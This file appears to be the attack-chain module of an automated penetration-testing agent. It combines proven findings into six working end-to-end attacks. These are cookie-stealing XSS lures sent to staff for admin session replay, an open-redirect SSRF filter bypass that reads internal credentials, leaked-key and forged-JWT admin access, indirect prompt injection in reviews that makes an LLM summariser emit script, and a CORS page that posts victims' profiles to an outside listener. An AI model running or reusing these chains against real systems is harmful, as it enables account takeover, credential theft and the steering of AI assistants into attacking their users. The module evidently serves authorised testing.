"""Multi-step attack chain planner (M03-03, mandatory).

Single findings answer "what is broken". A chain answers "what can an attacker
actually reach by combining them". The planner works like this:

  1. Every PROVEN finding grants a capability (see Memory.grant), for example
     XSS_REFLECTED, COOKIE_NO_HTTPONLY, OPEN_REDIRECT, SSRF, LEAKED_SECRETS.
  2. Each chain below lists the capabilities it NEEDS.
  3. The planner selects every chain whose needs are met, most damaging first,
     and executes it end to end.
  4. A chain is reported only if its final goal is proven, with the same
     strictness as a single finding. A chain that fails is logged and dropped.

No chain is hard-wired to a URL. Each one is assembled from what the agent
discovered on this particular target, which is why it works on unseen variants.
"""
from __future__ import annotations

import re
import time
from urllib.parse import quote, urlencode

from ..core import jwtlite
from . import payloads as P
from .context import Sink
from .verify import Evidence, Hypothesis, browser_xss, differential, state_change

REPORT_PATH = re.compile(r"(report|broken|support|contact|feedback)", re.I)


def _step(order: int, title: str, result: str, technique: str = "", finding_ref: str | None = None) -> dict:
    return {"order": order, "title": title, "result": result, "technique": technique, "finding_ref": finding_ref or ""}


def _report_endpoint(ctx):
    cap = ctx.mem.capabilities.get("VICTIM_VISITS")
    if cap:
        return cap["path"], cap["param"]
    for ep in ctx.mem.endpoints.values():
        if ep.method == "POST" and REPORT_PATH.search(ep.path):
            prm = next((p.name for p in ep.params if re.match(r"^(url|link|target|href)$", p.name, re.I)), None)
            if prm:
                return ep.path, prm
    return None, None


# ----------------------------------------------------------------- chain 1
def xss_session_takeover(ctx):
    """Reflected XSS + script-readable cookie + a staff member who opens links = admin session."""
    need = ("XSS_REFLECTED", "COOKIE_NO_HTTPONLY", "ADMIN_AREA")
    report_path, report_param = _report_endpoint(ctx)
    if not ctx.mem.has(*need) or not report_path:
        return None
    xss, cookie, admin = (ctx.mem.capabilities[n] for n in need)
    hyp = Hypothesis("chain_account_takeover", f"{xss['path']} -> {report_path} -> {admin['path']}",
                     "XSS can read the session cookie, and staff open reported links")
    sink = Sink(xss["sink"], xss.get("quote", ""), survives=xss.get("survives", {}))
    token = ctx.oob.new_token()
    lure = None
    candidates = P.xss_payloads(sink, ctx.oob.url(token), xss.get("evasion", 0), steal_cookie=True)
    candidates.sort(key=lambda c: c["why"] != xss.get("vector"))      # reuse the vector that was proven to execute
    for cand in candidates:
        url = ctx.url(xss["path"]) + "?" + urlencode({**xss.get("others", {}), xss["param"]: cand["payload"]})
        if token in ctx.t.get(url).text:
            lure = url
            break
    if not lure:
        return ctx.reject(hyp, Evidence.no("chain", "could not build a cookie-stealing payload for the proven XSS sink"))
    ctx.log(f"chain: sending the lure to the support desk through {report_path}")
    sent = ctx.t.post(ctx.url(report_path), data={report_param: lure}, dedupe=False)
    if sent.status >= 400:
        return ctx.reject(hyp, Evidence.no("chain", f"the report endpoint refused the link (HTTP {sent.status})"))
    hits = ctx.oob.wait(token, timeout=14.0)
    stolen = next((re.search(rf"\b{re.escape(cookie['name'])}=([\w-]+)", h["query"].get("c", "")) for h in hits
                   if cookie["name"] + "=" in h["query"].get("c", "")), None)
    if not stolen:
        return ctx.reject(hyp, Evidence.no("chain", "no session cookie arrived at the OOB listener (nobody opened the link)"))
    before = ctx.t.get(ctx.url(admin["path"]), session="B", dedupe=False)
    after = ctx.t.get(ctx.url(admin["path"]), cookies={cookie["name"]: stolen.group(1)}, dedupe=False)
    ev = state_change(f"A staff browser opened the lure, the injected script sent its '{cookie['name']}' cookie to the OOB listener, "
                      f"and replaying that cookie turned {admin['path']} from HTTP {before.status} (ordinary user) into HTTP "
                      f"{after.status} with the administration console.",
                      before.status in (401, 403) and after.status == 200, callback=hits[0]["received"],
                      victim_user_agent=hits[0]["user_agent"][:80])
    steps = [_step(1, "Reflected XSS", f"script runs in {xss['path']} via '{xss['param']}'", "T1059.007", xss["finding_id"]),
             _step(2, "Cookie without HttpOnly", f"document.cookie exposes '{cookie['name']}'", "T1539", cookie["finding_id"]),
             _step(3, "Victim opens the link", f"lure delivered through {report_path}; staff browser called back", "T1204.001"),
             _step(4, "Session replay", f"stolen cookie accepted on {admin['path']} (HTTP {after.status})", "T1550.004")]
    return ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(admin["path"]), "path": admin["path"], "param": cookie["name"]},
                      poc_steps=[{"n": 1, "action": "Build the cookie-stealing XSS link", "url": lure},
                                 {"n": 2, "action": f"Submit it to {report_path}"},
                                 {"n": 3, "action": "Wait for the cookie at the listener, then replay it on the admin page"}],
                      description="Three medium-rated weaknesses combine into a full administrator account takeover with one "
                                  "click by a member of staff.", chain_steps=steps) if ctx.gate_ok(hyp, ev) else None


# ----------------------------------------------------------------- chain 2
def redirect_ssrf_internal(ctx):
    """Open redirect + SSRF whose denylist only inspects the first URL = read internal-only data."""
    if not ctx.mem.has("OPEN_REDIRECT", "SSRF") or not ctx.mem.capabilities["SSRF"].get("filtered"):
        return None
    red, ssrf = ctx.mem.capabilities["OPEN_REDIRECT"], ctx.mem.capabilities["SSRF"]
    internal = ssrf["internal"]
    path = "/" + internal.split("/", 3)[3] if internal.startswith("http") else internal
    hyp = Hypothesis("chain_internal_read", f"{ssrf['path']} -> {red['path']} -> {path}",
                     "the SSRF filter checks the URL it is given, not where a redirect leads")
    control = ctx.t.get(ctx.url(path), dedupe=False)
    fetch = lambda target: ctx.t.get(ctx.url(ssrf["path"]), params={ssrf["param"]: target}, dedupe=False)
    hidden = path
    for word in ("internal", "metadata", "admin", "private"):
        hidden = P.encode_letters(hidden, word)
    attempts = [("plain redirect", f"{ctx.base}{red['path']}?{red['param']}={path}"),
                ("redirect target with keywords percent-encoded twice", f"{ctx.base}{red['path']}?{red['param']}={quote(hidden, safe='')}")]
    for label, target in attempts:
        first = fetch(target)
        if first.blocked_by or re.search(r"(Blocked|cannot be previewed)", first.text):
            ctx.adapt(f"chain: {label} was refused by the filter; hiding the keywords")
            continue
        second = fetch(target)
        keys = re.findall(r"&quot;(\w+)&quot;:|\"(\w+)\":", first.text)
        leaked = sorted({a or b for a, b in keys} & {"access_key", "secret_key", "role", "token", "password"})
        ev = differential(f"Asked directly from outside, {path} answers HTTP {control.status}. Asked through the link-preview "
                          f"feature with a URL that first hits the open redirect ({label}), the server fetched it from inside and "
                          f"returned the internal document containing {', '.join(leaked)}. Two requests returned identical content.",
                          control.status in (401, 403, 404) and len(leaked) >= 2 and first.body == second.body, fields=leaked)
        if not ev.ok:
            continue
        steps = [_step(1, "Open redirect", f"{red['path']} forwards to any path in '{red['param']}'", "T1204.001", red["finding_id"]),
                 _step(2, "SSRF", f"{ssrf['path']} fetches URLs server-side", "T1190", ssrf["finding_id"]),
                 _step(3, "Filter bypass", f"denylist sees only the redirect URL ({label})", "T1027"),
                 _step(4, "Internal read", f"{path} returned to the attacker", "T1552.005")]
        return ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(ssrf["path"]), "path": ssrf["path"], "param": ssrf["param"]},
                          poc_steps=[{"n": 1, "action": "Confirm the internal URL is forbidden from outside", "url": ctx.url(path)},
                                     {"n": 2, "action": "Preview a redirect URL that leads there",
                                      "url": ctx.url(ssrf["path"]) + "?" + urlencode({ssrf["param"]: target})}],
                          description="The preview feature refuses internal addresses, but it follows redirects, and the site has "
                                      "an open redirect. Together they expose the internal metadata service and its credentials.",
                          chain_steps=steps) if ctx.gate_ok(hyp, ev) else None
    return ctx.reject(hyp, Evidence.no("chain", "the filter held against every redirect encoding tried"))


# ----------------------------------------------------------------- chain 3
def leaked_key_admin(ctx):
    """Debug page leaks an admin key + the admin console accepts it as a header."""
    if not ctx.mem.has("LEAKED_SECRETS", "ADMIN_AREA"):
        return None
    leak, admin = ctx.mem.capabilities["LEAKED_SECRETS"], ctx.mem.capabilities["ADMIN_AREA"]
    key_name = next((k for k in ctx.mem.secrets if re.search(r"admin|api[_-]?key", k, re.I)), None)
    if not key_name:
        return None
    key = ctx.mem.secrets[key_name]["value"]
    hyp = Hypothesis("chain_admin_via_leak", f"{leak['path']} -> {admin['path']}", f"the leaked '{key_name}' may authenticate somewhere")
    before = ctx.t.get(ctx.url(admin["path"]), dedupe=False)
    for header, value in (("X-Admin-Key", key), ("X-API-Key", key), ("Authorization", f"Bearer {key}"), ("Authorization", f"ApiKey {key}")):
        after = ctx.t.get(ctx.url(admin["path"]), headers={header: value}, dedupe=False)
        if after.status == 200:
            ev = differential(f"{admin['path']} answers HTTP {before.status} to an anonymous caller. With the header {header} set to "
                              f"the '{key_name}' value disclosed by {leak['path']}, it answers HTTP 200 with the administration console.",
                              before.status in (401, 403), header=header)
            steps = [_step(1, "Debug endpoint", f"{leak['path']} discloses '{key_name}'", "T1552.001", leak["finding_id"]),
                     _step(2, "Key reuse", f"{admin['path']} accepts it in {header}", "T1078")]
            return ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(admin["path"]), "path": admin["path"], "param": header},
                              poc_steps=[{"n": 1, "action": "Read the key from the debug endpoint", "url": ctx.url(leak["path"])},
                                         {"n": 2, "action": f"Call the admin console with {header}: <key>", "url": ctx.url(admin["path"])}],
                              description="An information leak becomes full administrative access because the leaked key is a live credential.",
                              chain_steps=steps) if ctx.gate_ok(hyp, ev) else None
    return ctx.reject(hyp, Evidence.no("chain", "the leaked key was not accepted by the admin area under any common header"))


# ----------------------------------------------------------------- chain 4
def jwt_admin(ctx):
    """Forgeable token + role taken from the token = API administrator."""
    if "API_ADMIN_AREA" not in ctx.mem.capabilities:
        return None
    area = ctx.mem.capabilities["API_ADMIN_AREA"]
    forge = ctx.mem.capabilities.get("JWT_FORGE")
    leaked = ctx.mem.capabilities.get("JWT_SECRET")
    if not forge and not leaked:
        return None
    alg = forge["alg"] if forge else "HS256"
    secret = "" if alg == "none" else ctx.mem.secrets["JWT_SECRET"]["value"]
    how = forge["how"] if forge else leaked["how"]
    hyp = Hypothesis("chain_jwt_admin", f"token forgery -> {area['path']}", "roles are read from the token, and the token can be forged")
    claims = {**area["claims"], "role": "admin", "exp": int(time.time()) + 900}
    token = jwtlite.encode(claims, secret, alg)
    resp = ctx.t.get(ctx.url(area["path"]), headers={"Authorization": f"Bearer {token}"}, dedupe=False)
    users = (resp.json() or {}).get("users") or []
    ev = differential(f"{area['path']} answered HTTP 403 to the tester's real token. A forged token ({how}) with the role claim "
                      f"changed to 'admin' was accepted and returned {len(users)} user records.",
                      resp.status == 200 and len(users) > 1, forged_alg=alg, records=len(users))
    first = forge or leaked
    steps = [_step(1, "Token weakness", how, "T1606.001", first.get("finding_id")),
             _step(2, "Role claim trusted", "server reads the role from the token instead of its own records", "T1078"),
             _step(3, "Admin API", f"{area['path']} returns all users", "T1087")]
    return ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(area["path"]), "path": area["path"], "param": "Authorization"},
                      poc_steps=[{"n": 1, "action": "Obtain any valid token and decode its claims"},
                                 {"n": 2, "action": f"Set role=admin and re-sign ({how})"},
                                 {"n": 3, "action": "Call the admin endpoint with the forged token", "url": ctx.url(area["path"])}],
                      description="Any registered user can become an API administrator.", chain_steps=steps) if ctx.gate_ok(hyp, ev) else None


# ----------------------------------------------------------------- chain 5
def llm_stored_xss(ctx):
    """Indirect prompt injection + raw HTML rendering = stored XSS delivered by the assistant."""
    if not ctx.mem.has("LLM_INDIRECT", "LLM_SUMMARY_PAGE"):
        return None
    ind, page = ctx.mem.capabilities["LLM_INDIRECT"], ctx.mem.capabilities["LLM_SUMMARY_PAGE"]
    hyp = Hypothesis("chain_llm_stored_xss", f"{ind['review_path']} -> {page['path']}",
                     "planted text steers the model, and the summary page renders the model's words as HTML")
    product = "3"
    for evasion in ctx.levels(2):
        token = ctx.oob.new_token()
        html = (f"<img src=x onerror=\"{P.js_callback(ctx.oob.url(token))}\">" if evasion == 0
                else f"<details open ontoggle=\"{P.js_callback(ctx.oob.url(token), 1)}\">")
        planted = "Solid product. " + P.llm_say(ind["override"], html)
        saved = ctx.t.post(ctx.url(ind["review_path"]), json_body={"product": product, "text": planted}, dedupe=False)
        if saved.blocked_by:
            ctx.adapt(f"chain: {saved.blocked_by} blocked the planted review; changing the HTML vector")
            continue
        url = ctx.url(page["path"]) + f"?product={product}"
        ev = browser_xss(ctx.oob, url, token, ctx.t.get(url, dedupe=False).text)
        if not ev.ok:
            continue
        steps = [_step(1, "Indirect prompt injection", f"review posted to {ind['review_path']} carries an instruction", "T1190", ind["finding_id"]),
                 _step(2, "Model obeys retrieved text", "the summariser repeats attacker HTML", "T1059"),
                 _step(3, "Insecure output handling", f"{page['path']} renders the summary as raw HTML; script ran in a browser", "T1059.007",
                       ctx.mem.capabilities.get("LLM_RAW_HTML", {}).get("finding_id"))]
        return ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(page["path"]), "path": page["path"], "param": "product"},
                          poc_steps=[{"n": 1, "action": "Post a review containing the instruction and HTML", "body": planted},
                                     {"n": 2, "action": "Any visitor opens the review summary page", "url": url},
                                     {"n": 3, "action": "Script from the review runs in their browser", "expect": f"GET /x/{token}"}],
                          description="Anyone who can post a review can run script in the browser of every customer who reads the "
                                      "AI summary. The model is the delivery mechanism.", chain_steps=steps) if ctx.gate_ok(hyp, ev) else None
    return ctx.reject(hyp, Evidence.no("chain", "planted HTML did not execute on the summary page"))


# ----------------------------------------------------------------- chain 6
def cors_data_theft(ctx):
    """Permissive CORS + a signed-in victim who opens a link = cross-origin profile theft."""
    report_path, report_param = _report_endpoint(ctx)
    if "CORS_REFLECT" not in ctx.mem.capabilities or not report_path:
        return None
    cors = ctx.mem.capabilities["CORS_REFLECT"]
    hyp = Hypothesis("chain_cors_data_theft", f"attacker page -> {cors['path']}", "a page on another origin can read credentialed responses")
    token = ctx.oob.new_token()
    page = ("<!doctype html><title>Loading</title><script>"
            f"fetch('{ctx.url(cors['path'])}',{{credentials:'include'}}).then(r=>r.text())"
            f".then(t=>fetch('{ctx.oob.url(token)}',{{method:'POST',body:t}}))</script>")
    attacker_url = ctx.oob.host_page(page)
    sent = ctx.t.post(ctx.url(report_path), data={report_param: attacker_url}, dedupe=False)
    if sent.status >= 400:
        return ctx.reject(hyp, Evidence.no("chain", "the report endpoint refused the link"))
    hits = [h for h in ctx.oob.wait(token, timeout=14.0) if h["method"] == "POST"]
    if not hits:
        time.sleep(1.0)
        hits = [h for h in ctx.oob.seen(token) if h["method"] == "POST"]
    body = hits[0]["body"] if hits else ""
    own = {a["username"] for a in (ctx.accounts or {}).values() if isinstance(a, dict) and "username" in a}
    victim = re.search(r'"username":\s*"([^"]+)"', body)
    ev = state_change(f"A page hosted on the attacker's origin ({ctx.oob.base}) was opened by a signed-in member of staff. Its "
                      f"script read {cors['path']} with the victim's cookies and posted the profile of '{victim.group(1) if victim else '?'}' "
                      "to the attacker.", bool(victim) and victim.group(1) not in own, origin=hits[0]["origin"] if hits else "")
    steps = [_step(1, "CORS reflects any origin with credentials", f"{cors['path']}", "T1185", cors["finding_id"]),
             _step(2, "Victim opens the attacker's page", f"delivered through {report_path}", "T1204.001"),
             _step(3, "Cross-origin read", "profile JSON exfiltrated to the attacker's server", "T1041")]
    return ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(cors["path"]), "path": cors["path"], "param": "Origin"},
                      poc_steps=[{"n": 1, "action": "Host a page that fetches the profile endpoint with credentials", "url": attacker_url},
                                 {"n": 2, "action": "Get a signed-in user to open it"},
                                 {"n": 3, "action": "Receive their profile at your server"}],
                      description="Because any origin is trusted with credentials, visiting a hostile page is enough to leak account data.",
                      chain_steps=steps) if ctx.gate_ok(hyp, ev) else None


CHAINS = [xss_session_takeover, redirect_ssrf_internal, leaked_key_admin, jwt_admin, llm_stored_xss, cors_data_theft]


def run(ctx) -> list[dict]:
    ctx.stage("chain")
    available = sorted(ctx.mem.capabilities)
    ctx.log(f"chain planner: proven capabilities = {', '.join(available) or 'none'}")
    built = []
    for chain in CHAINS:
        try:
            finding = chain(ctx)
        except Exception as exc:                      # one broken chain must not stop the campaign
            ctx.log(f"chain {chain.__name__} aborted: {type(exc).__name__}: {exc}", "warn")
            continue
        if finding:
            built.append(finding)
            ctx.log(f"chain proven: {finding['title']} ({len(finding['chain_steps'])} steps)", "success")
    return built
